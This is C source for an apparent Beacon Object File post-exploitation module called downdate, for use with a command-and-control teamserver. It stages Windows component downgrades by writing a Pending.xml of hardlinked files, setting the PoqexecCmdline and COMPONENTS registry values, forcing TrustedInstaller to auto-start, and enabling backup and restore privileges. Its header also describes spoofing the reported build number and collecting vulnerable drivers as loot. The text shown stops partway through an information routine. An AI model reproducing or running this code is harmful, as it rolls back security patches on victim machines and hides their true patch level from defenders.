/*
 * downdate — Windows component downgrade / build spoof / vulnerable binary collector (Maelstrom Coffee BOF)
 *
 * Pure C, no CRT, no windows.h. All Win32 imports via DECLSPEC_IMPORT DLL$Func (audited by tools/bof_audit.py).
 * All output via CALLBACK_OUTPUT (never CALLBACK_ERROR -> session and InlineExecute stay clean).
 *
 * Commands (arg0 int):
 *   0 CMD_INFO     — OS build (registry + RtlGetVersion), admin, VBS, TrustedInstaller start, pending state
 *   1 CMD_STAGE    — build Pending.xml with HardlinkFile entries, backup current files, set CBS/SideBySide
 *                    registry keys. Reboot ONLY when F_REBOOT is set. Suite-coherent WinSxS resolution
 *                    picks ONE oldest shared revision for all src="auto" entries (no mixed-CU kernel sets).
 *   2 CMD_ROLLBACK — stage rollback Pending.xml from backup copies (manifest-driven or explicit dst list)
 *   3 CMD_COLLECT  — copy target drivers/DLLs to local staging dir and report COLLECTED<TAB>path lines
 *                    (Python wrapper then pulls them into teamserver loot via native download)
 *   4 CMD_SPOOF    — set CurrentBuild / CurrentBuildNumber / UBR registry values (or restore with F_RESTORE_VER).
 *                    Cosmetic for winver / registry readers; RtlGetVersion still reports ntoskrnl build.
 */
#include <stdint.h>
#include <stddef.h>

#define DLLIMP __declspec(dllimport)
#define WINAPI __attribute__((stdcall))
#define CALLBACK_OUTPUT 0x0

typedef void *HANDLE;
typedef void *HKEY;
typedef unsigned long DWORD;
typedef unsigned int UINT;
typedef int BOOL;
typedef unsigned char BYTE;
typedef unsigned short WORD;
typedef unsigned short WCHAR;
typedef long LONG;
typedef size_t SIZE_T;
typedef char *LPSTR;
typedef const char *LPCSTR;

typedef struct { DWORD LowPart; LONG HighPart; } LUID, *PLUID;
typedef struct { DWORD PrivilegeCount; struct { LUID Luid; DWORD Attributes; } Privileges[1]; } TOKEN_PRIVILEGES;
typedef struct { DWORD dwLowDateTime; DWORD dwHighDateTime; } FILETIME;
typedef struct {
    DWORD dwFileAttributes;
    FILETIME ftCreationTime, ftLastAccessTime, ftLastWriteTime;
    DWORD nFileSizeHigh, nFileSizeLow, dwReserved0, dwReserved1;
    char cFileName[260];
    char cAlternateFileName[14];
} WIN32_FIND_DATAA;

typedef struct {
    DWORD dwSignature, dwStrucVersion, dwFileVersionMS, dwFileVersionLS;
    DWORD dwProductVersionMS, dwProductVersionLS, dwFileFlagsMask, dwFileFlags;
    DWORD dwFileOS, dwFileType, dwFileSubtype, dwFileDateMS, dwFileDateLS;
} VS_FIXEDFILEINFO;

typedef struct {
    DWORD dwOSVersionInfoSize, dwMajorVersion, dwMinorVersion, dwBuildNumber, dwPlatformId;
    WCHAR szCSDVersion[128];
} OSVERSIONINFOW;

typedef struct {
    DWORD cb; char *lpReserved, *lpDesktop, *lpTitle;
    DWORD dwX, dwY, dwXSize, dwYSize, dwXCountChars, dwYCountChars, dwFillAttribute, dwFlags;
    WORD wShowWindow, cbReserved2; BYTE *lpReserved2;
    HANDLE hStdInput, hStdOutput, hStdError;
} DD_STARTUPINFOA;
typedef struct { HANDLE hProcess, hThread; DWORD dwProcessId, dwThreadId; } DD_PROCESS_INFORMATION;

typedef struct {
    char *original, *buffer;
    int length, size;
} datap;

DLLIMP void BeaconDataParse(datap *p, char *buf, int size);
DLLIMP int BeaconDataInt(datap *p);
DLLIMP int BeaconDataLength(datap *p);
DLLIMP char *BeaconDataExtract(datap *p, int *size);
DLLIMP void BeaconPrintf(int type, const char *fmt, ...);
DLLIMP BOOL BeaconIsAdmin(void);

/* KERNEL32 */
DLLIMP DWORD WINAPI KERNEL32$GetLastError(void);
DLLIMP HANDLE WINAPI KERNEL32$GetProcessHeap(void);
DLLIMP void *WINAPI KERNEL32$HeapAlloc(HANDLE, DWORD, SIZE_T);
DLLIMP BOOL WINAPI KERNEL32$HeapFree(HANDLE, DWORD, void *);
DLLIMP BOOL WINAPI KERNEL32$CloseHandle(HANDLE);
DLLIMP HANDLE WINAPI KERNEL32$CreateFileA(LPCSTR, DWORD, DWORD, void *, DWORD, DWORD, HANDLE);
DLLIMP BOOL WINAPI KERNEL32$WriteFile(HANDLE, const void *, DWORD, DWORD *, void *);
DLLIMP BOOL WINAPI KERNEL32$ReadFile(HANDLE, void *, DWORD, DWORD *, void *);
DLLIMP DWORD WINAPI KERNEL32$GetFileSize(HANDLE, DWORD *);
DLLIMP DWORD WINAPI KERNEL32$SetFilePointer(HANDLE, long, long *, DWORD);
DLLIMP BOOL WINAPI KERNEL32$CopyFileA(LPCSTR, LPCSTR, BOOL);
DLLIMP BOOL WINAPI KERNEL32$CreateDirectoryA(LPCSTR, void *);
DLLIMP DWORD WINAPI KERNEL32$GetFileAttributesA(LPCSTR);
DLLIMP HANDLE WINAPI KERNEL32$FindFirstFileA(LPCSTR, WIN32_FIND_DATAA *);
DLLIMP BOOL WINAPI KERNEL32$FindNextFileA(HANDLE, WIN32_FIND_DATAA *);
DLLIMP BOOL WINAPI KERNEL32$FindClose(HANDLE);
DLLIMP DWORD WINAPI KERNEL32$ExpandEnvironmentStringsA(LPCSTR, LPSTR, DWORD);
DLLIMP DWORD WINAPI KERNEL32$GetEnvironmentVariableA(LPCSTR, LPSTR, DWORD);
DLLIMP BOOL WINAPI KERNEL32$CreateProcessA(LPCSTR, LPSTR, void *, void *, BOOL, DWORD, void *, LPCSTR, void *, void *);
DLLIMP DWORD WINAPI KERNEL32$WaitForSingleObject(HANDLE, DWORD);
DLLIMP BOOL WINAPI KERNEL32$GetExitCodeProcess(HANDLE, DWORD *);

/* ADVAPI32 */
DLLIMP BOOL WINAPI ADVAPI32$OpenProcessToken(HANDLE, DWORD, HANDLE *);
DLLIMP BOOL WINAPI ADVAPI32$LookupPrivilegeValueA(LPCSTR, LPCSTR, PLUID);
DLLIMP BOOL WINAPI ADVAPI32$AdjustTokenPrivileges(HANDLE, BOOL, TOKEN_PRIVILEGES *, DWORD, void *, DWORD *);
DLLIMP LONG WINAPI ADVAPI32$RegOpenKeyExA(HKEY, LPCSTR, DWORD, DWORD, HKEY *);
DLLIMP LONG WINAPI ADVAPI32$RegCreateKeyExA(HKEY, LPCSTR, DWORD, LPSTR, DWORD, DWORD, void *, HKEY *, DWORD *);
DLLIMP LONG WINAPI ADVAPI32$RegSetValueExA(HKEY, LPCSTR, DWORD, DWORD, const BYTE *, DWORD);
DLLIMP LONG WINAPI ADVAPI32$RegQueryValueExA(HKEY, LPCSTR, DWORD *, DWORD *, BYTE *, DWORD *);
DLLIMP LONG WINAPI ADVAPI32$RegCloseKey(HKEY);
DLLIMP LONG WINAPI ADVAPI32$RegLoadKeyA(HKEY, LPCSTR, LPCSTR);
DLLIMP LONG WINAPI ADVAPI32$RegDeleteKeyA(HKEY, LPCSTR);
DLLIMP LONG WINAPI ADVAPI32$RegDeleteValueA(HKEY, LPCSTR);
DLLIMP LONG WINAPI ADVAPI32$RegSetKeySecurity(HKEY, DWORD, void *);
DLLIMP LONG WINAPI ADVAPI32$RegGetKeySecurity(HKEY, DWORD, void *, DWORD *);
DLLIMP BOOL WINAPI ADVAPI32$GetSecurityDescriptorDacl(void *, int *, void **, int *);
DLLIMP BOOL WINAPI ADVAPI32$InitializeAcl(void *, DWORD, DWORD);
DLLIMP BOOL WINAPI ADVAPI32$AddAccessDeniedAce(void *, DWORD, DWORD, void *);
DLLIMP BOOL WINAPI ADVAPI32$AddAce(void *, DWORD, DWORD, void *, DWORD);
DLLIMP BOOL WINAPI ADVAPI32$InitializeSecurityDescriptor(void *, DWORD);
DLLIMP BOOL WINAPI ADVAPI32$SetSecurityDescriptorDacl(void *, int, void *, int);
DLLIMP BOOL WINAPI ADVAPI32$MakeSelfRelativeSD(void *, void *, DWORD *);
DLLIMP DWORD WINAPI ADVAPI32$SetNamedSecurityInfoA(char *, DWORD, DWORD, void *, void *, void *, void *);
DLLIMP BOOL WINAPI ADVAPI32$GetSecurityDescriptorOwner(void *, void **, int *);
DLLIMP BOOL WINAPI ADVAPI32$CreateWellKnownSid(int, void *, void *, DWORD *);
DLLIMP BOOL WINAPI ADVAPI32$GetAce(void *, DWORD, void **);
DLLIMP BOOL WINAPI ADVAPI32$AddAccessAllowedAce(void *, DWORD, DWORD, void *);
DLLIMP BOOL WINAPI ADVAPI32$IsValidAcl(void *);
DLLIMP BOOL WINAPI ADVAPI32$SetSecurityDescriptorOwner(void *, void *, int);
DLLIMP BOOL WINAPI ADVAPI32$StartServiceA(HANDLE, DWORD, const char **);
DLLIMP HANDLE WINAPI ADVAPI32$OpenSCManagerA(LPCSTR, LPCSTR, DWORD);
DLLIMP HANDLE WINAPI ADVAPI32$OpenServiceA(HANDLE, LPCSTR, DWORD);
DLLIMP BOOL WINAPI ADVAPI32$ChangeServiceConfigA(HANDLE, DWORD, DWORD, DWORD, LPCSTR, LPCSTR, DWORD *, LPCSTR, LPCSTR, LPCSTR, LPCSTR);
DLLIMP BOOL WINAPI ADVAPI32$QueryServiceConfigA(HANDLE, void *, DWORD, DWORD *);
DLLIMP BOOL WINAPI ADVAPI32$CloseServiceHandle(HANDLE);
DLLIMP BOOL WINAPI ADVAPI32$ControlService(HANDLE, DWORD, void *);
DLLIMP BOOL WINAPI ADVAPI32$QueryServiceStatus(HANDLE, void *);
DLLIMP void WINAPI KERNEL32$Sleep(DWORD);
DLLIMP BOOL WINAPI ADVAPI32$InitiateSystemShutdownA(LPCSTR, LPSTR, DWORD, BOOL, BOOL);

/* VERSION */
DLLIMP DWORD WINAPI VERSION$GetFileVersionInfoSizeA(LPCSTR, DWORD *);
DLLIMP BOOL WINAPI VERSION$GetFileVersionInfoA(LPCSTR, DWORD, DWORD, void *);
DLLIMP BOOL WINAPI VERSION$VerQueryValueA(const void *, LPCSTR, void **, UINT *);

/* NTDLL */
DLLIMP LONG WINAPI NTDLL$RtlGetVersion(OSVERSIONINFOW *);

#define INVALID_HANDLE_VALUE ((HANDLE)(LONG)(-1))
#define GENERIC_READ    0x80000000u
#define GENERIC_WRITE   0x40000000u
#define OPEN_EXISTING   3u
#define OPEN_ALWAYS     4u
#define CREATE_ALWAYS   2u
#define FILE_ATTRIBUTE_NORMAL 0x80u
#define FILE_ATTRIBUTE_DIRECTORY 0x10u
#define INVALID_FILE_ATTRIBUTES 0xffffffffu

#define HKEY_LOCAL_MACHINE ((HKEY)(uintptr_t)0x80000002u)
#define KEY_READ       0x20019u
#define KEY_SET_VALUE  0x0002u
#define KEY_WRITE      0x20006u
#define REG_SZ         1u
#define REG_EXPAND_SZ  2u
#define REG_BINARY     3u
#define REG_DWORD      4u
#define REG_MULTI_SZ   7u

#define TOKEN_ADJUST_PRIVILEGES 0x20u
#define TOKEN_QUERY 0x08u
#define SE_PRIVILEGE_ENABLED 2u

#define SC_MANAGER_CONNECT 0x0001u
#define SERVICE_CHANGE_CONFIG 0x0002u
#define SERVICE_QUERY_CONFIG 0x0004u
#define SERVICE_NO_CHANGE 0xffffffffu
#define SERVICE_AUTO_START 2u

#define HEAP_ZERO_MEMORY 0x8u

#define PENDING_ID "916ae75edb30da0146730000dc1be027"

#define CMD_INFO     0
#define CMD_STAGE    1
#define CMD_ROLLBACK 2
#define CMD_COLLECT  3
#define CMD_SPOOF    4
#define CMD_LOCKDOWN 5
#define CMD_UNLOCK   6

#define F_REBOOT        1
#define F_DRYRUN        2
#define F_COHERENT      4
#define F_FORCE         8
#define F_NO_TI_START   16
#define F_RESTORE_VER   32
#define F_LK_SOFT       64
#define F_CLEAR_PENDING 128
#define F_LK_STOP       256

#define WRITE_DAC 0x00040000u
#define DELETE_ACCESS 0x00010000u
#define SERVICE_STOP_RIGHT 0x0020u
#define SERVICE_QUERY_STATUS_RIGHT 0x0004u
#define DACL_SEC_INFO 4u

#define MAX_PAIRS 16
#define MAX_CANDS 32

#define uout(...) BeaconPrintf(CALLBACK_OUTPUT, __VA_ARGS__)

typedef struct {
    DWORD ms, ls;
    char path[560];
} Cand;

typedef struct {
    char src[520];
    char dst[520];
    char res[600];
    DWORD sms, sls, dms, dls;
    int has_sver, has_dver, is_auto;
} Pair;

static size_t dd_strlen(const char *s) {
    size_t n = 0;
    if (!s) return 0;
    while (s[n]) n++;
    return n;
}

static void dd_memcpy(void *d, const void *s, size_t n) {
    BYTE *dd = (BYTE *)d;
    const BYTE *ss = (const BYTE *)s;
    for (size_t i = 0; i < n; i++) dd[i] = ss[i];
}

static void dd_memset(void *d, int c, size_t n) {
    BYTE *dd = (BYTE *)d;
    for (size_t i = 0; i < n; i++) dd[i] = (BYTE)c;
}

static int dd_memcmp(const void *a, const void *b, size_t n) {
    const BYTE *x = (const BYTE *)a, *y = (const BYTE *)b;
    for (size_t i = 0; i < n; i++) if (x[i] != y[i]) return (int)x[i] - (int)y[i];
    return 0;
}

static void dd_copy(char *d, const char *s, size_t cap) {
    size_t i = 0;
    if (!cap) return;
    if (!s) { d[0] = 0; return; }
    while (s[i] && i + 1 < cap) { d[i] = s[i]; i++; }
    d[i] = 0;
}

static void dd_append(char *d, const char *s, size_t cap) {
    size_t dl = dd_strlen(d);
    if (dl >= cap) return;
    dd_copy(d + dl, s, cap - dl);
}

static int dd_cmp(const char *a, const char *b) {
    while (*a && *a == *b) { a++; b++; }
    return (unsigned char)*a - (unsigned char)*b;
}

static int dd_icmp(const char *a, const char *b) {
    while (*a && *b) {
        int ca = *a, cb = *b;
        if (ca >= 'A' && ca <= 'Z') ca += 32;
        if (cb >= 'A' && cb <= 'Z') cb += 32;
        if (ca != cb) return ca - cb;
        a++; b++;
    }
    return (unsigned char)*a - (unsigned char)*b;
}

static void ver_str(DWORD ms, DWORD ls, char *buf, size_t cap) {
    unsigned a = (ms >> 16) & 0xffffu, b = ms & 0xffffu, c = (ls >> 16) & 0xffffu, d = ls & 0xffffu;
    char *p = buf;
    unsigned vals[4] = { a, b, c, d };
    for (int i = 0; i < 4; i++) {
        char tmp[8];
        int k = 0;
        unsigned v = vals[i];
        if (v == 0) tmp[k++] = '0';
        while (v > 0 && k < 7) { tmp[k++] = (char)('0' + (v % 10)); v /= 10; }
        while (k > 0 && (size_t)(p - buf) + 1 < cap) *p++ = tmp[--k];
        if (i < 3 && (size_t)(p - buf) + 1 < cap) *p++ = '.';
    }
    *p = 0;
}

static const char *basename_a(const char *p) {
    const char *b = p, *c = p;
    while (*c) { if (*c == '\\') b = c + 1; c++; }
    return b;
}

static void norm_path(const char *in, char *out, size_t cap) {
    char tmp[520];
    tmp[0] = 0;
    if (in) {
        DWORD n = KERNEL32$ExpandEnvironmentStringsA(in, tmp, sizeof(tmp));
        if (n == 0 || n >= sizeof(tmp)) dd_copy(tmp, in, sizeof(tmp));
    }
    for (size_t i = 0; tmp[i]; i++) if (tmp[i] == '/') tmp[i] = '\\';
    dd_copy(out, tmp, cap);
}

static int file_exists(const char *p) {
    DWORD a = KERNEL32$GetFileAttributesA(p);
    return (a != INVALID_FILE_ATTRIBUTES && !(a & FILE_ATTRIBUTE_DIRECTORY)) ? 1 : 0;
}

static int read_file_ver(const char *path, DWORD *ms, DWORD *ls) {
    DWORD dummy = 0;
    DWORD sz = VERSION$GetFileVersionInfoSizeA(path, &dummy);
    if (!sz || sz > (16u << 20)) return 0;
    BYTE *buf = (BYTE *)KERNEL32$HeapAlloc(KERNEL32$GetProcessHeap(), HEAP_ZERO_MEMORY, sz);
    if (!buf) return 0;
    int ok = 0;
    if (VERSION$GetFileVersionInfoA(path, 0, sz, buf)) {
        VS_FIXEDFILEINFO *fi = NULL;
        UINT len = 0;
        if (VERSION$VerQueryValueA(buf, "\\", (void **)&fi, &len) && fi && len >= 16 && fi->dwSignature == 0xFEEF04BDu) {
            *ms = fi->dwFileVersionMS;
            *ls = fi->dwFileVersionLS;
            ok = 1;
        }
    }
    KERNEL32$HeapFree(KERNEL32$GetProcessHeap(), 0, buf);
    return ok;
}

static int enable_priv(const char *name) {
    HANDLE tok = NULL;
    if (!ADVAPI32$OpenProcessToken((HANDLE)(uintptr_t)-1, TOKEN_ADJUST_PRIVILEGES | TOKEN_QUERY, &tok) || !tok)
        return 0;
    TOKEN_PRIVILEGES tp;
    dd_memset(&tp, 0, sizeof(tp));
    tp.PrivilegeCount = 1;
    tp.Privileges[0].Attributes = SE_PRIVILEGE_ENABLED;
    int ok = 0;
    if (ADVAPI32$LookupPrivilegeValueA(NULL, name, &tp.Privileges[0].Luid))
        ok = ADVAPI32$AdjustTokenPrivileges(tok, 0, &tp, 0, NULL, NULL) ? 1 : 0;
    KERNEL32$CloseHandle(tok);
    return ok;
}

static int is_vbs_running(void) {
    HKEY h = NULL;
    int vbs = 0;
    if (ADVAPI32$RegOpenKeyExA(HKEY_LOCAL_MACHINE, "SYSTEM\\CurrentControlSet\\Control\\DeviceGuard", 0, KEY_READ, &h) == 0) {
        DWORD val = 0, cb = 4, type = 0;
        if (ADVAPI32$RegQueryValueExA(h, "EnableVirtualizationBasedSecurity", NULL, &type, (BYTE *)&val, &cb) == 0 && val == 1)
            vbs = 1;
        ADVAPI32$RegCloseKey(h);
    }
    return vbs;
}

static int reg_read_dword(HKEY root, const char *sub, const char *name, DWORD *out) {
    HKEY h = NULL;
    if (ADVAPI32$RegOpenKeyExA(root, sub, 0, KEY_READ, &h) != 0) return 0;
    DWORD val = 0, cb = 4, type = 0;
    LONG rc = ADVAPI32$RegQueryValueExA(h, name, NULL, &type, (BYTE *)&val, &cb);
    ADVAPI32$RegCloseKey(h);
    if (rc != 0 || type != REG_DWORD) return 0;
    *out = val;
    return 1;
}

static int reg_read_sz(HKEY root, const char *sub, const char *name, char *buf, DWORD cap) {
    HKEY h = NULL;
    if (ADVAPI32$RegOpenKeyExA(root, sub, 0, KEY_READ, &h) != 0) return 0;
    DWORD cb = cap, type = 0;
    LONG rc = ADVAPI32$RegQueryValueExA(h, name, NULL, &type, (BYTE *)buf, &cb);
    ADVAPI32$RegCloseKey(h);
    if (rc != 0 || cb == 0) { if (cap) buf[0] = 0; return 0; }
    if (cb >= cap) cb = cap - 1;
    buf[cb] = 0;
    return 1;
}

static int reg_write_dword(HKEY root, const char *sub, const char *name, DWORD val) {
    HKEY h = NULL;
    LONG rc = ADVAPI32$RegCreateKeyExA(root, sub, 0, NULL, 0, KEY_WRITE, NULL, &h, NULL);
    if (rc != 0) return 0;
    rc = ADVAPI32$RegSetValueExA(h, name, 0, REG_DWORD, (const BYTE *)&val, 4);
    ADVAPI32$RegCloseKey(h);
    return rc == 0;
}

static int reg_write_sz(HKEY root, const char *sub, const char *name, const char *val) {
    HKEY h = NULL;
    LONG rc = ADVAPI32$RegCreateKeyExA(root, sub, 0, NULL, 0, KEY_WRITE, NULL, &h, NULL);
    if (rc != 0) return 0;
    rc = ADVAPI32$RegSetValueExA(h, name, 0, REG_SZ, (const BYTE *)val, (DWORD)dd_strlen(val) + 1);
    ADVAPI32$RegCloseKey(h);
    return rc == 0;
}

static int reg_write_multisz(HKEY root, const char *sub, const char *name, const char *val) {
    size_t n = dd_strlen(val);
    DWORD bytes = (DWORD)(2 * n + 4);
    BYTE *w = (BYTE *)KERNEL32$HeapAlloc(KERNEL32$GetProcessHeap(), HEAP_ZERO_MEMORY, bytes);
    if (!w) return 0;
    for (size_t i = 0; i < n; i++) { w[2 * i] = (BYTE)val[i]; w[2 * i + 1] = 0; }
    HKEY h = NULL;
    LONG rc = ADVAPI32$RegCreateKeyExA(root, sub, 0, NULL, 0, KEY_WRITE, NULL, &h, NULL);
    if (rc == 0) {
        rc = ADVAPI32$RegSetValueExA(h, name, 0, REG_MULTI_SZ, w, bytes);
        ADVAPI32$RegCloseKey(h);
    }
    KERNEL32$HeapFree(KERNEL32$GetProcessHeap(), 0, w);
    return rc == 0;
}

static void ensure_dir(const char *path) {
    char tmp[560];
    dd_copy(tmp, path, sizeof(tmp));
    for (size_t i = 1; tmp[i]; i++) {
        if (tmp[i] == '\\') {
            tmp[i] = 0;
            KERNEL32$CreateDirectoryA(tmp, NULL);
            tmp[i] = '\\';
        }
    }
    KERNEL32$CreateDirectoryA(tmp, NULL);
}

/* Returns 0 on success or Win32 error (GetLastError) on write failure */
static DWORD write_pending_xml(const char *xml_path, Pair *pairs, int npairs) {
    HANDLE hf = KERNEL32$CreateFileA(xml_path, GENERIC_WRITE, 0, NULL, CREATE_ALWAYS, FILE_ATTRIBUTE_NORMAL, NULL);
    if (hf == INVALID_HANDLE_VALUE) return KERNEL32$GetLastError();
    DWORD gle = 0, w = 0;
    const char *head =
        "<?xml version='1.0' encoding='utf-8'?>\r\n"
        "<PendingTransaction Version=\"3.1\" WcpVersion=\"10.0.22621.2567 (WinBuild.160101.0800)\" Identifier=\"" PENDING_ID "\">\r\n"
        "\t<Transactions>\r\n\t</Transactions>\r\n\t<ChangeList>\r\n\t</ChangeList>\r\n"
        "\t<POQ postAction=\"reboot\">\r\n";
    const char *tail =
        "\t</POQ>\r\n\t<POQ>\r\n\t</POQ>\r\n"
        "\t<InstallerQueue Length=\"0x00000000\">\r\n\t</InstallerQueue>\r\n"
        "\t<RollbackInformation>\r\n\t\t<AdminHints>\r\n\t\t</AdminHints>\r\n\t</RollbackInformation>\r\n"
        "</PendingTransaction>\r\n";
    if (!KERNEL32$WriteFile(hf, head, (DWORD)dd_strlen(head), &w, NULL)) gle = KERNEL32$GetLastError();
    for (int i = 0; i < npairs && !gle; i++) {
        const char *p1 = "\t\t<HardlinkFile source=\"\\??\\";
        const char *p2 = "\" destination=\"\\??\\";
        const char *p3 = "\" />\r\n";
        /* write path text (escape & < > if present) */
        KERNEL32$WriteFile(hf, p1, (DWORD)dd_strlen(p1), &w, NULL);
        for (int part = 0; part < 2; part++) {
            if (part == 1) KERNEL32$WriteFile(hf, p2, (DWORD)dd_strlen(p2), &w, NULL);
            const char *s = part == 0 ? pairs[i].res : pairs[i].dst;
            for (size_t k = 0; s[k]; k++) {
                char c = s[k];
                const char *rep = NULL;
                if (c == '&') rep = "&amp;";
                else if (c == '<') rep = "&lt;";
                else if (c == '>') rep = "&gt;";
                if (rep) KERNEL32$WriteFile(hf, rep, (DWORD)dd_strlen(rep), &w, NULL);
                else KERNEL32$WriteFile(hf, &c, 1, &w, NULL);
            }
        }
        KERNEL32$WriteFile(hf, p3, (DWORD)dd_strlen(p3), &w, NULL);
    }
    if (!gle) {
        if (!KERNEL32$WriteFile(hf, tail, (DWORD)dd_strlen(tail), &w, NULL)) gle = KERNEL32$GetLastError();
    }
    KERNEL32$CloseHandle(hf);
    return gle;
}

/* SCM start-type set (returns 1 ok, else 0) */
static int set_ti_start(DWORD start_type, DWORD *prev_start) {
    HANDLE scm = ADVAPI32$OpenSCManagerA(NULL, NULL, SC_MANAGER_CONNECT);
    if (!scm) return 0;
    HANDLE svc = ADVAPI32$OpenServiceA(scm, "TrustedInstaller", SERVICE_CHANGE_CONFIG | SERVICE_QUERY_CONFIG);
    if (!svc) { ADVAPI32$CloseServiceHandle(scm); return 0; }
    if (prev_start) {
        BYTE qbuf[256];
        DWORD need = 0;
        dd_memset(qbuf, 0, sizeof(qbuf));
        if (ADVAPI32$QueryServiceConfigA(svc, qbuf, sizeof(qbuf), &need))
            *prev_start = *(DWORD *)(qbuf + 4); /* SERVICE_CONFIG.dwStartType is second DWORD (after dwServiceType) */
    }
    BOOL ok = ADVAPI32$ChangeServiceConfigA(svc, SERVICE_NO_CHANGE, start_type, SERVICE_NO_CHANGE,
                                           NULL, NULL, NULL, NULL, NULL, NULL, NULL);
    ADVAPI32$CloseServiceHandle(svc);
    ADVAPI32$CloseServiceHandle(scm);
    return ok ? 1 : 0;
}

static int register_pending_keys(const char *xml_path, int no_ti) {
    int ok = 1;
    if (!no_ti) {
        DWORD prev = 0;
        if (set_ti_start(SERVICE_AUTO_START, &prev)) {
            reg_write_dword(HKEY_LOCAL_MACHINE, "SOFTWARE\\downdate", "ti_start", prev);
            uout("[+] TrustedInstaller set to auto-start (previous start type %lu saved)\n", (unsigned long)prev);
        } else {
            uout("[!] Failed to set TrustedInstaller auto-start via SCM (gle=%lu)\n", (unsigned long)KERNEL32$GetLastError());
            ok = 0;
        }
    }

    /* PoqexecCmdline: <win>\\System32\\poqexec.exe /display_progress \\??\\<xml_path> */
    char cmdline[900];
    char win[64];
    win[0] = 0;
    if (KERNEL32$GetEnvironmentVariableA("SystemRoot", win, sizeof(win)) == 0 || !win[0])
        dd_copy(win, "C:\\Windows", sizeof(win));
    dd_copy(cmdline, win, sizeof(cmdline));
    dd_append(cmdline, "\\System32\\poqexec.exe /display_progress \\??\\", sizeof(cmdline));
    dd_append(cmdline, xml_path, sizeof(cmdline));

    if (reg_write_multisz(HKEY_LOCAL_MACHINE, "SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\SideBySide\\Configuration",
                          "PoqexecCmdline", cmdline)) {
        uout("[+] Registered PoqexecCmdline: %s\n", cmdline);
    } else {
        uout("[-] Failed to write PoqexecCmdline registry value\n");
        ok = 0;
    }

    enable_priv("SeBackupPrivilege");
    enable_priv("SeRestorePrivilege");
    LONG lrc = ADVAPI32$RegLoadKeyA(HKEY_LOCAL_MACHINE, "COMPONENTS", "C:\\Windows\\System32\\config\\COMPONENTS");
    if (lrc != 0 && lrc != 183) {
        uout("[-] RegLoadKey(HKLM\\COMPONENTS) failed (rc=%ld). Aborting identifier write.\n", (long)lrc);
        return 0;
    }
    /* Build UTF-16LE ASCII identifier + single trailing zero byte exactly like upstream (2*32+1 = 65 bytes) */
    BYTE idbuf[65];
    const char *id = PENDING_ID;
    for (int i = 0; i < 32; i++) { idbuf[2 * i] = (BYTE)id[i]; idbuf[2 * i + 1] = 0; }
    idbuf[64] = 0;
    HKEY ch = NULL;
    if (ADVAPI32$RegOpenKeyExA(HKEY_LOCAL_MACHINE, "COMPONENTS", 0, KEY_SET_VALUE, &ch) == 0) {
        LONG rc = ADVAPI32$RegSetValueExA(ch, "PendingXmlIdentifier", 0, REG_BINARY, idbuf, 65);
        ADVAPI32$RegCloseKey(ch);
        if (rc == 0) uout("[+] Set HKLM\\COMPONENTS\\PendingXmlIdentifier\n");
        else { uout("[-] Failed to set PendingXmlIdentifier (rc=%ld)\n", (long)rc); ok = 0; }
    } else {
        uout("[-] Cannot open HKLM\\COMPONENTS for write after hive load\n");
        ok = 0;
    }
    return ok;
}

static void print_info(void) {
    char cbuild[64], cbn[64], prod[128], disp[64];
    DWORD ubr = 0;
    cbuild[0] = cbn[0] = prod[0] = disp[0] = 0;
    reg_read_sz(HKEY_LOCAL_MACHINE, "SOFTWARE\\Microsoft\\Windows NT\\CurrentVersion", "CurrentBuild", cbuild, sizeof(cbuild));
    reg_read_sz(HKEY_LOCAL_MACHINE, "SOFTWARE\\Microsoft\\Windows NT\\CurrentVersion", "CurrentBuildNumber", cbn, sizeof(cbn));
    reg_read_sz(HKEY_LOCAL_MACHINE, "SOFTWARE\\Microsoft\\Windows NT\\CurrentVersion", "ProductName", prod, sizeof(prod));
    reg_read_sz(HKEY_LOCAL_MACHINE, "SOFTWARE\\Microsoft\\Windows NT\\CurrentVersion", "DisplayVersion", disp, sizeof(disp));
    reg_read_dword(HKEY_LOCAL_MACHINE, "SOFTWARE\\Microsoft\\Windows NT\\CurrentVersion", "UBR", &ubr);
    uout("[*] Product: %s (%s)\n", prod[0] ? prod : "?", disp[0] ? disp : "?");
    uout("[*] Registry build: CurrentBuild=%s CurrentBuildNumber=%s UBR=%lu (%s.%lu)\n",
         cbuild, cbn, (unsigned long)ubr, cbuild[0] ? cbuild : "0", (unsigned long)ubr);

    OSVERSIONINFOW vi;
    dd_memset(&vi, 0, sizeof(vi));
    vi.dwOSVersionInfoSize = sizeof(vi);
    if (NTDLL$RtlGetVersion(&vi) == 0)
        uout("[*] RtlGetVersion (ntoskrnl): %lu.%lu.%lu\n", (unsigned long)vi.dwMajorVersion,
             (unsigned long)vi.dwMinorVersion, (unsigned long)vi.dwBuildNumber);

    uout("[*] Elevated admin: %s | VBS configured: %s\n", BeaconIsAdmin() ? "yes" : "no", is_vbs_running() ? "yes" : "no");

    DWORD tistart = 0;
    if (reg_read_dword(HKEY_LOCAL_MACHINE, "SYSTEM\\CurrentControlSet\\Services\\TrustedInstaller", "Start", &tistart))
        uout("[*] TrustedInstaller Start=%lu\n", (unsigned long)tistart);

    char poq[600];
    poq[0] = 0;
    if (reg_read_sz(HKEY_LOCAL_MACHINE, "SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\SideBySide\\Configuration", "PoqexecCmdline", poq, sizeof(poq)))
        uout("[*] Existing PoqexecCmdline: %s\n", poq);
    HKEY ch = NULL;
    if (ADVAPI32$RegOpenKeyExA(HKEY_LOCAL_MACHINE, "COMPONENTS", 0, KEY_READ, &ch) == 0) {
        ADVAPI32$RegCloseKey(ch);
        uout("[*] HKLM\\COMPONENTS hive is loaded\n");
    }
    const char *usvcs[5] = { "wuauserv", "WaaSMedicSvc", "UsoSvc", "BITS", "DoSvc" };
    uout("[*] Update services Start values:");
    for (int i = 0; i < 5; i++) {
        char sk[128], sv[64];
        DWORD st = 0;
        dd_copy(sk, "SYSTEM\\CurrentControlSet\\Services\\", sizeof(sk));
        dd_append(sk, usvcs[i], sizeof(sk));
        int has = reg_read_dword(HKEY_LOCAL_MACHINE, sk, "Start", &st);
        if (has) {
            char num[16]; int k = 0; DWORD v = st;
            if (!v) num[k++] = '0';
            char rev[16]; int r = 0;
            while (v) { rev[r++] = (char)('0' + (v % 10)); v /= 10; }
            while (r) num[k++] = rev[--r];
            num[k] = 0;
            dd_copy(sv, " ", sizeof(sv)); dd_append(sv, usvcs[i], sizeof(sv)); dd_append(sv, "=", sizeof(sv)); dd_append(sv, num, sizeof(sv));
        } else {
            dd_copy(sv, " ", sizeof(sv)); dd_append(sv, usvcs[i], sizeof(sv)); dd_append(sv, "=?", sizeof(sv));
        }
        uout("%s", sv);
    }
    uout("\n");
